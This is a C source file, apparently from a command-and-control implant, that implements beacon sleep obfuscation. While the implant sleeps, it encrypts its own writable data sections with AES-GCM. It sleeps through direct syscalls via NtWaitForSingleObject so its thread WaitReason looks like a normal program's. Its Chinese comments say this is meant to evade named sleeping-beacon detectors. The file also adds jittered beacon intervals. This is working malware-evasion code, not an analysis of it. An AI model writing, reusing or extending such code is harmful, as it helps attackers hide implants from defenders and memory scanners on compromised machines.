#include "WaitMask.h"
#include "Syscalls.h"
#include "ApiLoader.h"
#include "Crypt.h"
#include "utils.h"

#define MAX_SLEEP_REGIONS 128
static PVOID g_SleepRegions[MAX_SLEEP_REGIONS];
static SIZE_T g_SleepRegionSizes[MAX_SLEEP_REGIONS];
static int g_SleepRegionCount = 0;
static BYTE g_SleepKey[16];

void SleepObfInit()
{
	for (int i = 0; i < 16; i++)
		g_SleepKey[i] = (BYTE)(GenerateRandom32() & 0xFF);
}

void SleepObfTrackRegion(PVOID addr, SIZE_T size)
{
	if (g_SleepRegionCount < MAX_SLEEP_REGIONS && size > (SIZE_T)(GCM_NONCE_SIZE + GCM_TAG_SIZE)) {
		g_SleepRegions[g_SleepRegionCount] = addr;
		g_SleepRegionSizes[g_SleepRegionCount] = size;
		g_SleepRegionCount++;
	}
}

static void SleepEncrypt()
{
	if (g_SleepRegionCount == 0) return;

	unsigned char* buf = NULL;

	for (int i = 0; i < g_SleepRegionCount; i++) {
		PBYTE p = (PBYTE)g_SleepRegions[i];
		SIZE_T sz = g_SleepRegionSizes[i];
		SIZE_T plainLen = sz - GCM_NONCE_SIZE - GCM_TAG_SIZE;

		if (plainLen <= 0) continue;

		buf = (unsigned char*)MemAllocLocal(sz);
		if (!buf) continue;
		memcpy(buf + GCM_NONCE_SIZE, p, plainLen);

		AESGCMEncrypt(buf + GCM_NONCE_SIZE, plainLen, g_SleepKey, buf, buf + GCM_NONCE_SIZE, buf + GCM_NONCE_SIZE + plainLen);
		memcpy(p, buf, sz);
		MemFreeLocal((LPVOID*)&buf, (ULONG)sz);
	}
}

static void SleepDecrypt()
{
	if (g_SleepRegionCount == 0) return;

	unsigned char* buf = NULL;

	for (int i = 0; i < g_SleepRegionCount; i++) {
		PBYTE p = (PBYTE)g_SleepRegions[i];
		SIZE_T sz = g_SleepRegionSizes[i];
		SIZE_T plainLen = sz - GCM_NONCE_SIZE - GCM_TAG_SIZE;

		if (plainLen <= 0) continue;

		buf = (unsigned char*)MemAllocLocal(plainLen);
		if (!buf) continue;

		if (AESGCMDecrypt(p + GCM_NONCE_SIZE, plainLen, g_SleepKey, p, buf, p + sz - GCM_TAG_SIZE)) {
			memcpy(p, buf, plainLen);
		}
		MemFreeLocal((LPVOID*)&buf, (ULONG)plainLen);
	}
}

/* 睡眠实现：用 NtWaitForSingleObject(NtCurrentProcess) 代替 NtDelayExecution。
   两者都睡同样的时间，但线程的 WaitReason 不同：
     NtDelayExecution            -> DelayExecution（"静止信标"检测的经典特征）
     NtWaitForSingleObject(self) -> UserRequest（与普通程序等待事件一致）
   社区里 Hunt-Sleeping-Beacons / BeaconHunter 一类检测就是盯 WaitReason 的。
   编译加 -DNO_WAITREASON_MASK 可退回 NtDelayExecution。 */
/* 只登记可写数据段：.text 里正在跑睡眠循环，加密它会立刻崩；.rdata 只读、写不进去。
   于是 .data / .bss（含密钥、profile、会话状态）是安全且有效的目标。 */
void SleepObfEnableForOwnImage(void)
{
#ifdef NO_SLEEP_MASK
	return;
#else
	HMODULE hSelf = ApiWin->GetModuleHandleA(NULL);
	if (!hSelf)
		return;

	PBYTE base = (PBYTE)hSelf;
	PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)base;
	if (dos->e_magic != IMAGE_DOS_SIGNATURE)
		return;
	PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(base + dos->e_lfanew);
	if (nt->Signature != IMAGE_NT_SIGNATURE)
		return;

	PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);
	for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
		BOOL writable = (sec[i].Characteristics & IMAGE_SCN_MEM_WRITE) != 0;
		BOOL execute  = (sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) != 0;
		if (writable && !execute && sec[i].Misc.VirtualSize >= (GCM_NONCE_SIZE + GCM_TAG_SIZE + 16))
			SleepObfTrackRegion(base + sec[i].VirtualAddress, sec[i].Misc.VirtualSize);
	}
#endif
}

void mySleep(ULONG ms)
{
	if (ms == 0) return;
	SleepEncrypt();
	LARGE_INTEGER delay;
	delay.QuadPart = -(LONGLONG)(ms * 10000);
#ifndef NO_WAITREASON_MASK
	NtWaitForSingleObject_SYSCALL(NtCurrentProcess(), FALSE, &delay);
#else
	NtDelayExecution_SYSCALL(FALSE, &delay);
#endif
	SleepDecrypt();
}

void WaitMask(ULONG worktime, ULONG sleepTime, ULONG jitter) 
{
	ULONG maxSleepTime = 0;
	if (worktime) {
		maxSleepTime = worktime * 1000;
	}
	else if (sleepTime) {
		maxSleepTime = sleepTime * 1000;
		if (jitter) {
			ULONG baseMs = maxSleepTime;
			ULONG halfRange = baseMs * jitter / 200;
			if (halfRange) {
				ULONG delta = GenerateRandom32() % (halfRange + 1);
				if (GenerateRandom32() & 1)
					maxSleepTime += delta;
				else
					maxSleepTime -= delta;
			}
		}
	}
	mySleep(maxSleepTime);
}

void WaitMaskWithEvent(HANDLE hEvent, ULONG worktime, ULONG sleepTime, ULONG jitter)
{
	ULONG maxSleepTime = 0;
	if (worktime) {
		maxSleepTime = worktime * 1000;
	}
	else if (sleepTime) {
		maxSleepTime = sleepTime * 1000;
		if (jitter) {
			ULONG baseMs = maxSleepTime;
			ULONG halfRange = baseMs * jitter / 200;
			if (halfRange) {
				ULONG delta = GenerateRandom32() % (halfRange + 1);
				if (GenerateRandom32() & 1)
					maxSleepTime += delta;
				else
					maxSleepTime -= delta;
			}
		}
	}

	if (hEvent) {
		LARGE_INTEGER timeout;
		timeout.QuadPart = -(LONGLONG)(maxSleepTime * 10000);
		SleepEncrypt();
		NTSTATUS status = NtWaitForSingleObject_SYSCALL(hEvent, FALSE, &timeout);
		SleepDecrypt();
		if (status == 0)
			ApiWin->ResetEvent(hEvent);
	}
	else {
		ApiWin->Sleep(maxSleepTime);
	}
}
